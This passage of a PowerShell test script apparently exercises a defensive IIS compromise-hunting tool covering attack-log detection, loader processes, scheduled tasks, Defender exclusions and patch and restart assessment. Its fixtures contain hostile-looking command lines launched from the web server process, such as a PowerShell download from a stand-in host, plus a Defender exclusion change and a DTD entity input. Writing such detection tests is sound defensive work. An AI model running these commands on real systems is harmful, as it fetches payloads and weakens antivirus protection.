    Assert-True ((Get-NemesIISAttackAlert -Results @($otherAttack)) -match 'Log path unavailable in retained evidence') 'Missing retained paths are explicitly identified'
    Assert-True ($null -eq (Get-NemesIISAttackAlert -Results @())) 'No attack finding produces no alert'
    [IO.File]::WriteAllLines($attackLog, [string[]]$attackLines[0,4,5,6])
    $attackResult = @(Invoke-NemesIISChecks $attackOptions)[0]
    Assert-True ($attackResult.Status -eq 'Completed' -and $attackResult.Total -eq 0 -and $attackResult.Summary -match 'No matching') 'Benign partial indicators and non-URI content do not trigger attack alert'
    [IO.File]::WriteAllLines($attackLog, [string[]]@($attackLines[0]))
    $attackResult = @(Invoke-NemesIISChecks $attackOptions)[0]
    Assert-True ($attackResult.Status -eq 'Warning' -and $attackResult.Summary -match 'Parsed rows=0') 'Empty logs warn rather than implying attack coverage'
    Remove-Item -LiteralPath $attackLog
    Remove-Item -LiteralPath $attackRoot
    Write-Output 'PASS: Honeypot-shaped and encoded attack requests, false positives, evidence and alerting'

    $breakoutRoot = Join-Path $temp 'breakout-check'
    [void](New-Item -ItemType Directory -Path $breakoutRoot)
    [IO.File]::WriteAllLines((Join-Path $breakoutRoot 'fixture.log'), [string[]]$breakoutLines, (New-Object Text.UTF8Encoding($true)))
    $breakoutOptions = $options.Clone()
    $breakoutOptions.LogPath = $breakoutRoot; $breakoutOptions.CheckIds = @('NemesIISRequestShapes')
    $breakoutResult = @(Invoke-NemesIISChecks $breakoutOptions)[0]
    Assert-True ($breakoutResult.Status -eq 'Warning' -and $breakoutResult.Total -eq 5 -and $breakoutResult.Truncated) 'Breakout matches survive incomplete coverage and evidence limits'
    Assert-True ($breakoutResult.Summary -match 'characters=1') 'Oversized URI coverage gap is surfaced'
    Assert-True ((ConvertTo-NemesIISViewResult -Result $breakoutResult -Target 'localhost').InvestigationLead) 'Breakout matches surface incident guidance'
    [IO.File]::WriteAllLines((Join-Path $breakoutRoot 'fixture.log'), [string[]]$breakoutLines[0..1])
    $breakoutResult = @(Invoke-NemesIISChecks $breakoutOptions)[0]
    Assert-True ($breakoutResult.Status -eq 'Review' -and $breakoutResult.Total -eq 1) 'Complete logs with breakout matches require review'
    [IO.File]::WriteAllLines((Join-Path $breakoutRoot 'fixture.log'), [string[]]@($breakoutLines[0], 'GET /normal - 200'))
    $breakoutResult = @(Invoke-NemesIISChecks $breakoutOptions)[0]
    Assert-True ($breakoutResult.Status -eq 'Completed' -and $breakoutResult.Total -eq 0 -and $breakoutResult.Summary -match 'no match does not rule out') 'Clean results do not assert protection'
    [IO.File]::WriteAllLines((Join-Path $breakoutRoot 'fixture.log'), [string[]]@($breakoutLines[0]))
    $breakoutResult = @(Invoke-NemesIISChecks $breakoutOptions)[0]
    Assert-True ($breakoutResult.Status -eq 'Warning' -and $breakoutResult.Summary -match 'Parsed rows=0') 'Empty logs warn about missing breakout coverage'
    Remove-Item -LiteralPath (Join-Path $breakoutRoot 'fixture.log')
    Remove-Item -LiteralPath $breakoutRoot
    Write-Output 'PASS: NemesIIS request breakout detection, evidence, coverage and incident guidance'

    $aspOptions = $options.Clone(); $aspOptions.CheckIds = @('AspNetArtifacts'); $aspOptions.AspNetTempPaths = @($aspRoot)
    $aspResult = @(Invoke-NemesIISChecks $aspOptions)[0]
    Assert-True ($aspResult.Total -eq 9 -and $aspResult.Truncated -and $aspResult.Status -eq 'Warning') 'Artifact result preserves positive matches alongside coverage gaps'
    $aspView = ConvertTo-NemesIISViewResult -Result $aspResult -Target 'localhost'
    Assert-True $aspView.InvestigationLead 'Artifact matches surface incident guidance even with partial coverage'
    Assert-True ($aspView.EvidenceText -notmatch 'private-marker') 'Artifact preview omits payload text'
    $aspOptions.AspNetTempPaths = @((Join-Path $temp 'missing-aspnet'))
    $aspMissing = @(Invoke-NemesIISChecks $aspOptions)[0]
    Assert-True ($aspMissing.Status -eq 'Warning' -and $aspMissing.Summary -match 'Additional ASP.NET root unavailable') 'Unavailable custom scan paths warn without hiding other roots'
    $aspOptions.AspNetTempPaths = @()
    $aspClean = @(Invoke-NemesIISChecks $aspOptions)[0]
    Assert-True ($aspClean.Status -eq 'Completed' -and $aspClean.Total -eq 0 -and $aspClean.Summary -match 'No match does not rule out compromise') 'Empty scan is not presented as proof of protection'
    $script:aspDefaultFailure = $true; $aspOptions.AspNetTempPaths = @($aspRoot)
    $aspPartial = @(Invoke-NemesIISChecks $aspOptions)[0]
    Assert-True ($aspPartial.Total -eq 9 -and $aspPartial.Status -eq 'Warning' -and $aspPartial.Summary -match 'Mock default root discovery failure') 'Default root failure does not hide custom-root matches'
    $script:aspDefaultFailure = $false

    $cmgOptions = $options.Clone(); $cmgOptions.CheckIds = @('CMGInventory')
    $script:cmgMode = 'Found'
    $cmgResult = @(Invoke-NemesIISChecks $cmgOptions)[0]
    Assert-True ($cmgResult.Total -eq 2 -and $cmgResult.Details.Count -eq 1 -and $cmgResult.Truncated) 'All CMG records are counted when evidence is limited'
    Assert-True ($cmgResult.Status -eq 'Review' -and $cmgResult.Summary -match 'UNKNOWN' -and $cmgResult.Summary.Contains($script:NemesIISCMGGuidanceUrl)) 'Found CMGs direct users to guidance without claiming Azure patch status'
    $cmgJson = ConvertTo-NemesIISViewResult -Result $cmgResult -Target 'localhost' | ConvertTo-Json -Depth 8 | ConvertFrom-Json
    Assert-Equal $cmgJson.Details[0].Name 'cmg-one' 'CMG identity survives report serialization'
    $script:cmgMode = 'NoIdentity'
    Assert-Equal @(Invoke-NemesIISChecks $cmgOptions)[0].Status 'Warning' 'Unreadable CMG identity is a warning'
    $script:cmgMode = 'Denied'
    $cmgResult = @(Invoke-NemesIISChecks $cmgOptions)[0]
    Assert-True ($cmgResult.Status -eq 'Warning' -and $cmgResult.Summary -match 'UNKNOWN.*access denied') 'Provider failure is not reported as absence'
    $script:cmgMode = ''
    $cmgResult = @(Invoke-NemesIISChecks $cmgOptions)[0]
    Assert-True ($cmgResult.Status -eq 'Warning' -and $cmgResult.Summary -match 'No CMG.*RBAC') 'No visible CMGs does not establish hierarchy-wide absence'
    Write-Output 'PASS: CMG results, scope, errors, truncation and JSON evidence'

    $savedEvents = $script:events
    $script:events = @(
        (New-TestEvent ([datetime]'2026-12-10') '<Data Name="NewProcessName">C:\Windows\powershell.exe</Data><Data Name="ParentProcessName">C:\Windows\w3wp.exe</Data><Data Name="CommandLine">powershell -c iwr https://example.test/iis.exe</Data>'),
        (New-TestEvent ([datetime]'2026-12-10') '<Data Name="NewProcessName">C:\Windows\certutil.exe</Data><Data Name="ParentProcessName">C:\Windows\w3wp.exe</Data><Data Name="CommandLine"/>'),
        (New-TestEvent ([datetime]'2026-12-10') '<Data Name="NewProcessName">C:\Windows\cmd.exe</Data><Data Name="ParentProcessName">C:\Windows\w3wp.exe</Data><Data Name="CommandLine">cmd /c powershell dllhost.exe</Data>'),
        (New-TestEvent ([datetime]'2026-12-10') '<Data Name="NewProcessName">C:\Windows\cmd.exe</Data><Data Name="ParentProcessName">C:\Windows\w3wp.exe</Data><Data Name="CommandLine">cmd /c whoami</Data>')
    )
    $huntOptions = $options.Clone(); $huntOptions.CheckIds = @('LoaderProcesses'); $huntOptions.DetailLimit = 2
    $loader = @(Invoke-NemesIISChecks $huntOptions)[0]
    Assert-Equal $loader.Total 3 'Direct interpreter children and cmd wrappers counted, unrelated cmd excluded'
    Assert-True ($loader.Truncated -and $loader.Details.Count -eq 2) 'Loader evidence is bounded without reducing the total'
    Assert-True ($loader.Details[0].DownloadHint -and $loader.Details[0].LoaderNameHint) 'Download and loader names are separate text indicators'
    Assert-True ($loader.Status -eq 'Warning' -and $loader.Summary -match 'missing IIS command lines=1') 'Missing command line is retained and warns'
    Assert-True ((ConvertTo-NemesIISViewResult -Result $loader -Target 'localhost').InvestigationLead) 'Loader matches surface the investigation notice'
    $script:events = $savedEvents

    $systemTask = [Security.SecurityElement]::Escape('<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Principals><Principal><UserId>S-1-5-18</UserId></Principal></Principals><Actions><Exec><Command>powershell.exe</Command><Arguments>-File C:\test.ps1</Arguments></Exec></Actions></Task>')
    $userTask = [Security.SecurityElement]::Escape('<Task><Principals><Principal><UserId>CONTOSO\user</UserId></Principal></Principals></Task>')
    $created = New-TestEvent ([datetime]'2026-12-10') "<Data Name='TaskName'>\SystemTask</Data><Data Name='SubjectUserName'>Admin</Data><Data Name='TaskContent'>$systemTask</Data>"
    $created.Id = 4698
    $creatorSystem = New-TestEvent ([datetime]'2026-12-10') "<Data Name='TaskName'>\UserTask</Data><Data Name='SubjectUserName'>SYSTEM</Data><Data Name='TaskContent'>$userTask</Data>"
    $creatorSystem.Id = 4698
    $brokenTask = New-TestEvent ([datetime]'2026-12-10') "<Data Name='TaskName'>\Broken</Data><Data Name='TaskContent'>invalid xml</Data>"
    $brokenTask.Id = 4698
    $registration = New-TestEvent ([datetime]'2026-12-10') ''
    $registration.Id = 106
    $registration.Xml = '<Event><UserData><TaskRegistered xmlns="urn:task"><TaskName>\Registered</TaskName><UserContext>SYSTEM</UserContext></TaskRegistered></UserData></Event>'
    $oldRegistration = New-TestEvent ([datetime]'2026-10-10') '<Data Name="TaskName">\Old</Data>'
    $oldRegistration.Id = 106
    $defenderAdd = New-TestEvent ([datetime]'2026-12-10') '<Data Name="Old Value">Default\Exclusions\Paths\C:\test = 0x0</Data><Data Name="New Value">HKLM\Software\Microsoft\Windows Defender\Exclusions\Paths\C:\test = 0x0</Data>'
    $defenderAdd.Id = 5007
    $defenderRemove = New-TestEvent ([datetime]'2026-12-10') '<Data Name="Old Value">HKLM\Software\Microsoft\Windows Defender\Exclusions\Paths\C:\test = 0x0</Data><Data Name="New Value">Default\Exclusions\Paths\C:\test = 0x0</Data>'
    $defenderRemove.Id = 5007
    $defenderOther = New-TestEvent ([datetime]'2026-12-10') '<Data Name="Old Value">Default\Other</Data><Data Name="New Value">HKLM\Other</Data>'
    $defenderOther.Id = 5007
    $defenderBroken = New-TestEvent ([datetime]'2026-12-10') '<Data Name="New Value">HKLM\Other</Data>'
    $defenderBroken.Id = 5007
    $script:historicalEvents = @($created, $creatorSystem, $brokenTask, $registration, $oldRegistration,
        $defenderAdd, $defenderRemove, $defenderOther, $defenderBroken)
    $script:eventQueries = @()
    $huntOptions.CheckIds = @('TaskCreationEvents', 'DefenderExclusionEvents'); $huntOptions.DetailLimit = 10
    $historical = @(Invoke-NemesIISChecks $huntOptions)
    $tasks = $historical | Where-Object CheckId -eq 'TaskCreationEvents'
    Assert-Equal $tasks.Total 3 'SYSTEM task, malformed definition and 106 registration retained; creator is not run-as'
    Assert-Equal $tasks.Status 'Warning' 'Malformed task definition warns while retaining other records'
    Assert-Equal $tasks.Details[0].RunAs 'S-1-5-18' 'Run-as comes from the task definition'
    Assert-True ($tasks.Details[0].Actions -match 'powershell.exe.*test.ps1') 'Task execution action retained'
    $registered = $tasks.Details | Where-Object EventId -eq 106
    Assert-True ($registered.RegisteredBy -eq 'SYSTEM' -and $registered.RunAs -eq 'UNKNOWN') '106 UserContext is the registrant, not run-as'
    Assert-True ($tasks.Details[1].Note -match 'Incomplete event evidence') 'Malformed task XML is surfaced'
    Assert-Equal $tasks.Details[1].TimeCreated ([datetime]'2026-12-10') 'Malformed record retains its event timestamp'
    $defender = $historical | Where-Object CheckId -eq 'DefenderExclusionEvents'
    Assert-Equal $defender.Total 3 'Exclusion additions, removals and incomplete records retained; unrelated changes excluded'
    Assert-Equal $defender.Status 'Warning' 'Incomplete Defender event is surfaced'
    Assert-True ($defender.Details[0].Note -match 'possible addition or change' -and $defender.Details[0].OldValue -match 'Default') 'Both sides of possible addition retained'
    Assert-True ($defender.Details[1].Note -match 'not confirmed addition') 'Removal is not presented as an addition'
    Assert-True (@($script:eventQueries | Where-Object { $_.StartTime -ne $options.EventSince }).Count -eq 0) 'All historical sources use the selected date'
    $jsonEvidence = ConvertTo-NemesIISViewResult -Result $tasks -Target 'localhost' | ConvertTo-Json -Depth 8 | ConvertFrom-Json
    Assert-Equal $jsonEvidence.Details[0].Actions $tasks.Details[0].Actions 'Historical evidence survives report serialization'
    foreach ($result in $historical) {
        Assert-True (-not (ConvertTo-NemesIISViewResult -Result $result -Target 'localhost').InvestigationLead) 'Routine task registrations and Defender changes do not trigger incident notice'
    }
    $script:failedEventId = 106
    $partial = @(Invoke-NemesIISChecks $huntOptions | Where-Object CheckId -eq 'TaskCreationEvents')[0]
    Assert-True ($partial.Status -eq 'Warning' -and $partial.Total -eq 2 -and $partial.Summary -match '106.*access denied') 'Unavailable operational log preserves Security results and reports failure'
    $script:failedEventId = 4698
    $partial = @(Invoke-NemesIISChecks $huntOptions | Where-Object CheckId -eq 'TaskCreationEvents')[0]
    Assert-True ($partial.Status -eq 'Warning' -and $partial.Total -eq 1 -and $partial.Summary -match '4698.*access denied') 'Unavailable Security log preserves 106 registrations'
    $script:failedEventId = 5007
    $failedDefender = @(Invoke-NemesIISChecks $huntOptions | Where-Object CheckId -eq 'DefenderExclusionEvents')[0]
    Assert-True ($failedDefender.Status -eq 'Warning' -and $failedDefender.Summary -match '5007.*access denied') 'Defender log access failure is explicit'
    $script:failedEventId = 0
    $huntOptions.DetailLimit = 1
    $truncatedHunts = @(Invoke-NemesIISChecks $huntOptions)
    foreach ($result in $truncatedHunts) {
        Assert-True ($result.Total -eq 3 -and $result.Details.Count -eq 1 -and $result.Truncated) 'Historical counts remain complete when evidence is truncated'
    }
    $script:historicalEmptyMode = $true
    $emptyHistorical = @(Invoke-NemesIISChecks $huntOptions)
    Assert-Equal @($emptyHistorical | Where-Object Status -eq 'Warning').Count 2 'Empty historical logs warn about coverage'
    Assert-True (@($emptyHistorical | Where-Object { $_.Summary -match 'Collection errors' }).Count -eq 0) 'No-matching-events is not mislabeled as an access error'
    $script:historicalEmptyMode = $false
    $script:historicalEvents = @()
    $dtdError = ''
    try { [void](Get-NemesIISTaskDefinition '<!DOCTYPE Task [<!ENTITY x "test">]><Task>&x;</Task>') }
    catch { $dtdError = $_.Exception.Message }
    Assert-True ($dtdError -match '(?i)dtd') 'Untrusted task definitions cannot resolve DTD entities'
    Write-Output 'PASS: Loader, SYSTEM task, registration and Defender change hunts with partial and incomplete evidence'

    $emptyLogRoot = Join-Path $temp 'empty-log-root'
    [void](New-Item -ItemType Directory -Path $emptyLogRoot)
    '#Fields: cs-method cs-uri-stem cs-uri-query sc-status' | Set-Content -LiteralPath (Join-Path $emptyLogRoot 'empty.log')
    $emptyShapeOptions = $options.Clone()
    $emptyShapeOptions.LogPath = $emptyLogRoot; $emptyShapeOptions.CheckIds = @('IISRequestShapes')
    $emptyShape = @(Invoke-NemesIISChecks $emptyShapeOptions)[0]
    Assert-True ($emptyShape.Status -eq 'Warning' -and $emptyShape.Summary -match 'Parsed rows=0') 'An empty log cannot imply request-shape coverage'

    $options.CheckIds = @('IISPatchAssessment')
    $script:scanMode = 'IISMissing'; $script:hotfixMode = 'IIS'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-Equal $assessment.Status 'Action required' 'An offered IIS fix is actionable even when a matching record exists'
    Assert-True ($assessment.Summary -match 'KB5143584.*not installed|not installed.*KB5143584') 'IIS offer identifies the update'
    Assert-True ($assessment.Summary -match 'separate.*\.NET.*restart status is UNKNOWN') 'Separate CVE and independent restart state are explicit'
    $script:scanMode = ''; $script:hotfixMode = 'Empty'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-True ($assessment.Status -eq 'Action required' -and $assessment.Summary -match 'not proof of an unpatched') 'Missing known record prompts verification without a false verdict'
    $script:hotfixMode = 'IIS'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-True ($assessment.Status -eq 'Warning' -and $assessment.Summary -match 'protection remain.*UNKNOWN') 'Installed record does not claim protection'
    $script:scanMode = 'Error'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-True ($assessment.Status -eq 'Action required' -and $assessment.Summary -match 'Mock WSUS unavailable') 'IIS update scan failure is surfaced'
    $script:scanMode = ''; $script:hotfixMode = ''

    $options.CheckIds = @('WormTasks', 'DefenderExclusions')
    $script:taskMode = 'Found'
    $wormResults = @(Invoke-NemesIISChecks $options)
    $taskResult = $wormResults | Where-Object CheckId -eq 'WormTasks'
    Assert-Equal $taskResult.Total 1 'Known worm task is detected'
    Assert-True ($taskResult.Status -eq 'Review' -and $taskResult.Details[0].Actions -match 'powershell.exe') 'Task action retained without claiming compromise'
    Assert-True ((ConvertTo-NemesIISViewResult -Result $taskResult -Target 'localhost').InvestigationLead) 'Known task match displays incident guidance'
    $defenderResult = $wormResults | Where-Object CheckId -eq 'DefenderExclusions'
    Assert-True ($defenderResult.Status -eq 'Review' -and $defenderResult.Details[0].Type -eq 'ExclusionPath') 'Defender exclusions are reviewable inventory'
    Assert-True (-not (ConvertTo-NemesIISViewResult -Result $defenderResult -Target 'localhost').InvestigationLead) 'An ordinary exclusion is not treated as a compromise lead'
    $script:taskMode = 'Error'; $script:defenderMode = 'Error'
    $failedChecks = @(Invoke-NemesIISChecks $options)
    Assert-Equal @($failedChecks | Where-Object Status -eq 'Error').Count 2 'Task and Defender collection errors are explicit'
    Assert-True (($failedChecks | Where-Object CheckId -eq 'WormTasks').Summary -match 'Mock task access denied') 'Task access error is retained'
    $script:taskMode = ''; $script:defenderMode = ''
    $noTasks = @(Invoke-NemesIISChecks @{ CheckIds = @('WormTasks'); DetailLimit = 5; Role = 'IIS server' })[0]
    Assert-True ($noTasks.Total -eq 0 -and $noTasks.Summary -match 'does not rule it out') 'No known task names never rules out compromise'
    Write-Output 'PASS: Separate IIS CVE assessment, worm task names and Defender exclusion inventory'

    $candidates = @(Get-NemesIISSccmWebCandidates -Path 'D:\Program Files\SMS_CCM\SMS_BGB' `
        -IISRoots @('E:\custom\SMS_CCM\SMS_MP') -DriveRoots @('D:\', 'E:\'))
    Assert-True ($candidates -contains 'D:\SMS_CCM\SMS_BGB') 'Same-drive relocated SCCM folder is a candidate'
    Assert-True ($candidates -contains 'E:\custom\SMS_CCM\SMS_BGB') 'SCCM root from another IIS mapping is a candidate'
    Assert-True ($candidates -contains 'E:\SMS_CCM\SMS_BGB') 'Other fixed drives are checked at bounded SCCM roots'
    Assert-Equal @(Get-NemesIISSccmWebCandidates -Path 'D:\other\site' -IISRoots @() -DriveRoots @('D:\')).Count 0 'Unrelated IIS paths are never guessed'
    Assert-Equal @(Get-NemesIISSccmWebCandidates -Path 'D:\SMS_CCM\..\other' -IISRoots @() -DriveRoots @('D:\')).Count 0 'Traversal is not used to construct candidate paths'
    & {
        $driveRoot = Join-Path $temp 'drive'
        $candidateDir = Join-Path $driveRoot 'SMS_CCM/SMS_BGB'
        [void](New-Item -ItemType Directory -Path $candidateDir -Force)
        $candidateFile = Join-Path $candidateDir 'candidate.aspx'
        'Fixture' | Set-Content -LiteralPath $candidateFile
        (Get-Item -LiteralPath $candidateFile).LastWriteTime = [datetime]'2026-12-10'
        [void](New-PSDrive -Name D -PSProvider FileSystem -Root $driveRoot)
        try {
            function Get-NemesIISFixedDriveRoots { 'D:\' }
            function Get-WebApplication { [pscustomobject]@{ Path = '/BGB'; PhysicalPath = 'D:\Program Files\SMS_CCM\SMS_BGB' } }
            $options.CheckIds = @('WebFiles'); $options.DetailLimit = 5
            $scan = @(Invoke-NemesIISChecks $options)[0]
            Assert-Equal $scan.Status 'Warning' 'Missing configured mapping remains a coverage warning'
            Assert-Equal $scan.Total 2 'Other roots and relocated candidate are both scanned'
            Assert-True ($scan.Summary -match 'Configured web directory unavailable.*D:.*Program Files.*SMS_BGB') 'Missing IIS path remains visible'
            Assert-True ($scan.Summary -match 'Alternative candidate selected, not verified as the IIS mapping: D:\\SMS_CCM\\SMS_BGB') 'Candidate is explicitly identified without claiming an IIS mapping'
            Assert-True (@($scan.Details | Where-Object FullName -match 'candidate\.aspx').Count -eq 1) 'Candidate file evidence survives partial coverage'
            function Get-WebApplication { [pscustomobject]@{ Path = '/BGB'; PhysicalPath = 'Z:\Program Files\SMS_CCM\SMS_BGB' } }
            $scan = @(Invoke-NemesIISChecks $options)[0]
            Assert-True ($scan.Summary -match 'Alternative candidate selected.*D:\\SMS_CCM\\SMS_BGB') 'A missing original drive does not prevent candidate discovery'
            function Get-WebApplication { [pscustomobject]@{ Path = '/missing'; PhysicalPath = 'D:\missing-web-root' } }
            $scan = @(Invoke-NemesIISChecks $options)[0]
            Assert-True ($scan.Status -eq 'Warning' -and $scan.Total -gt 0 -and $scan.Summary -match 'missing-web-root') 'An unresolved unrelated root does not erase accessible evidence'
        }
        finally { Remove-PSDrive -Name D }
    }
    $options.DetailLimit = 1
    Write-Output 'PASS: Relocated SCCM root discovery and partial web-scan evidence'

    $options.CheckIds = @('PatchAssessment')
    $options.PatchSince = [datetime]'2020-01-01'
    $script:hotfixMode = 'Empty'; $script:scanMode = ''
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-Equal $assessment.Status 'Action required' 'Zero post-release hotfix records is actionable'
    Assert-True ($assessment.Summary -match '2026-12-08.*UNKNOWN.*not confirmed unpatched') 'No hotfixes never proves the server is unpatched; date is fixed'
    $script:hotfixMode = ''; $script:scanMode = 'Missing'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-Equal $assessment.Status 'Action required' 'Applicable known CVE update reported missing is actionable despite unrelated hotfixes'
    Assert-True ($assessment.Summary -match 'not installed: KB5137287') 'Missing update KB is visible even with a one-row evidence limit'
    $options.DetailLimit = 5
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-True (@($assessment.Details | Where-Object { $_.Identifier -eq 'KB5137287' -and $_.Notes -match 'Hidden=True' }).Count -eq 1) 'Missing hidden update KB retained as evidence'
    $script:scanMode = 'Error'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-Equal $assessment.Status 'Action required' 'WSUS scan failure is actionable'
    Assert-True ($assessment.Summary -match 'Mock WSUS unavailable') 'WSUS error is surfaced'
    $script:hotfixMode = 'Error'; $script:scanMode = ''
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-Equal $assessment.Status 'Action required' 'Hotfix inventory failure is actionable'
    Assert-True ($assessment.Summary -match 'Mock hotfix inventory failure') 'Hotfix failure is surfaced'
    $script:hotfixMode = ''; $script:scanMode = 'Unrelated'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-Equal $assessment.Status 'Warning' 'Unrelated update is not labelled a missing CVE fix'
    Assert-True ($assessment.Summary -match 'UNKNOWN') 'Empty CVE match cannot prove protection'
    $script:scanMode = ''
    $script:lastBoot = [datetime]'2026-12-10T18:00:00'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-Equal $assessment.Status 'Action required' 'Boot before identified fix installation is actionable'
    Assert-True ($assessment.Summary -match 'NOT RESTARTED since KB5137287:.*2026-12-10.*2026-12-12') 'Restart result names boot, identified KB and install date'
    $restartEvidence = @($assessment.Details | Where-Object Finding -eq 'Restart assessment')
    Assert-Equal $restartEvidence.Count 1 'Restart assessment included in exported evidence'
    Assert-Equal $restartEvidence[0].Identifier 'KB5137287' 'Restart evidence identifies the installed patch'
    $script:lastBoot = [datetime]'2026-12-13T08:00:00'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-Equal $assessment.Status 'Warning' 'Boot after a known patch does not prove security'
    Assert-True ($assessment.Summary -match 'Restart observed after KB5137287.*2026-12-12.*2026-12-13.*does not confirm protection') 'Later boot is reported with its limitations'
    $script:scanMode = 'Missing'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-Equal $assessment.Status 'Action required' 'Restart observed does not override a missing update offer'
    Assert-True ($assessment.Summary -match 'not installed: KB5137287') 'Conflicting update offer remains visible'
    $script:scanMode = ''
    $script:lastBoot = [datetime]'2026-12-12T23:59:00'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-Equal $assessment.Status 'Warning' 'Same-day boot and patch is inconclusive'
    Assert-True ($assessment.Summary -match 'Restart UNKNOWN.*same day.*date only') 'Date-only ambiguity explained'
    $script:lastBoot = [datetime]'2026-12-13T08:00:00'
    $script:hotfixMode = 'MixedDates'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-True ($assessment.Summary -match 'Restart UNKNOWN.*has no usable installation date') 'Any undated identified fix prevents an after-all-fixes claim'
    $script:hotfixMode = 'Undated'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-True ($assessment.Summary -match 'Restart UNKNOWN.*no installation date') 'Missing installation date remains unknown'
    $script:hotfixMode = 'Offering'; $beforeCim = $script:cimCalls
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-True ($assessment.Summary -match 'Restart UNKNOWN.*did not identify an installed known CVE fix') 'Offering KB is not treated as an installed fix'
    Assert-Equal $script:cimCalls $beforeCim 'No restart lookup is made without a known actual CVE fix'
    $script:hotfixMode = ''; $script:osBuild = '17763'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-True ($assessment.Summary -match 'Restart UNKNOWN.*no known CVE fix for server build') 'KBs for a different server build do not count as installed fixes'
    $script:osBuild = '99999'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-True ($assessment.Summary -match 'Restart UNKNOWN.*not covered') 'Unsupported builds do not yield a restart conclusion'
    $script:osBuild = '20348'; $script:productType = 1
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-True ($assessment.Summary -match 'Restart UNKNOWN.*not covered') 'Windows client is not misidentified as a server'
    $script:productType = 3; $script:bootMode = 'Error'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-True ($assessment.Summary -match 'Restart UNKNOWN.*Mock CIM access denied') 'Boot lookup errors are surfaced'
    $script:bootMode = ''; $script:lastBoot = $null
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-True ($assessment.Summary -match 'Restart UNKNOWN.*LastBootUpTime is unavailable') 'Missing boot time is surfaced'
    $script:lastBoot = [datetime]'2026-12-13T08:00:00'
    foreach ($case in @(
        @{ Build = '14393'; Kb = 'KB5137295' },
        @{ Build = '17763'; Kb = 'KB5137289' },
        @{ Build = '20348'; Kb = 'KB5137284' },
        @{ Build = '26100'; Kb = 'KB5137282' }
    )) {
        $script:osBuild = $case.Build
        $fixture = [pscustomobject]@{ HotFixID = $case.Kb; InstalledOn = [datetime]'2026-12-11' }
        $restart = Get-NemesIISRestartAssessment -Hotfixes @($fixture)
        Assert-True ($restart.Message -match "Restart observed after $($case.Kb)") "Known fix recognized for server build $($case.Build)"
    }
    $script:osBuild = '20348'
    $script:lastBoot = [datetime]'2026-12-11T08:00:00'
    $multiple = @(
        [pscustomobject]@{ HotFixID = 'KB5137287'; InstalledOn = [datetime]'2026-12-10' },
        [pscustomobject]@{ HotFixID = 'KB5137284'; InstalledOn = [datetime]'2026-12-12' }
    )
    $restart = Get-NemesIISRestartAssessment -Hotfixes $multiple
    Assert-True ($restart.ActionRequired -and $restart.Identifier -eq 'KB5137284') 'Latest dated known fix controls restart assessment'
    $script:lastBoot = [datetime]'2026-12-13T08:00:00'
    $options.Role = 'IIS server'
    $assessment = @(Invoke-NemesIISChecks $options)[0]
    Assert-Equal $assessment.Role 'IIS server' 'Standalone IIS server label is retained in assessment results'
    $options.Role = 'Distribution point'
    $options.DetailLimit = 1; $options.PatchSince = [datetime]'2026-12-08'
    $script:scanMode = ''
    Write-Output 'PASS: Restart before, after and same-day, unavailable evidence and IIS server role'
    Write-Output 'PASS: CVE update assessment flags missing updates and incomplete evidence without false protection claims'

    $originalEvents = $script:events
    $script:events = @($emptyFields)
    $options.CheckIds = @('RecentProcesses', 'IISProcesses', 'PostPatchProcesses')
    $processResults = @(Invoke-NemesIISChecks $options)
    Assert-Equal $processResults.Count 3 'All affected process checks return results'
    Assert-Equal @($processResults | Where-Object Status -eq 'Error').Count 0 'Empty event XML values do not abort process checks'
    Assert-Equal ($processResults | Where-Object CheckId -eq 'IISProcesses').Total 1 'IIS process detected with empty XML fields'
    Assert-Equal ($processResults | Where-Object CheckId -eq 'IISProcesses').Status 'Warning' 'Empty IIS command line remains an evidence warning'
    Assert-True (($processResults | Where-Object CheckId -eq 'IISProcesses').Summary -match 'missing IIS command lines=1') 'Missing command line count retained'
    Assert-Equal ($processResults | Where-Object CheckId -eq 'PostPatchProcesses').Total 1 'Follow-up check retains the IIS process'
    $script:events = $originalEvents
    Write-Output 'PASS: Empty event fields do not abort process checks or hide missing evidence'

    $options.CheckIds = @('IISProcesses', 'Retention')
    $script:eventFailure = 'Empty'
    $empty = @(Invoke-NemesIISChecks $options)
    Assert-Equal @($empty | Where-Object Status -eq 'Warning').Count 2 'No events yields explicit warnings'
    $script:eventFailure = 'Denied'
    $denied = @(Invoke-NemesIISChecks $options)
    Assert-Equal @($denied | Where-Object Status -eq 'Error').Count 2 'Access errors not swallowed'
    Assert-True ($denied[0].Summary -match 'access denied') 'Access error message preserved'
    $options.CheckIds = @('LogInventory', 'Indicators', 'RecentUpdates')
    $options.LogPath = Join-Path $temp 'missing'
    $missing = @(Invoke-NemesIISChecks $options)
    Assert-Equal @($missing | Where-Object Status -eq 'Error').Count 2 'Missing log root does not look clean'
    Assert-Equal ($missing | Where-Object CheckId -eq 'RecentUpdates').Status 'Review' 'Independent checks continue after failures'
    Write-Output 'PASS: No events, access denial, unavailable logs and independent failure isolation'

    $uiPath = Join-Path $PSScriptRoot 'NemesIIS.UI.ps1'
    $tokens = $null; $parseErrors = $null
    $ast = [Management.Automation.Language.Parser]::ParseFile($uiPath, [ref]$tokens, [ref]$parseErrors)
    Assert-Equal $parseErrors.Count 0 'UI syntax parses'
    $xamlAssignment = $ast.Find({
        param($node)
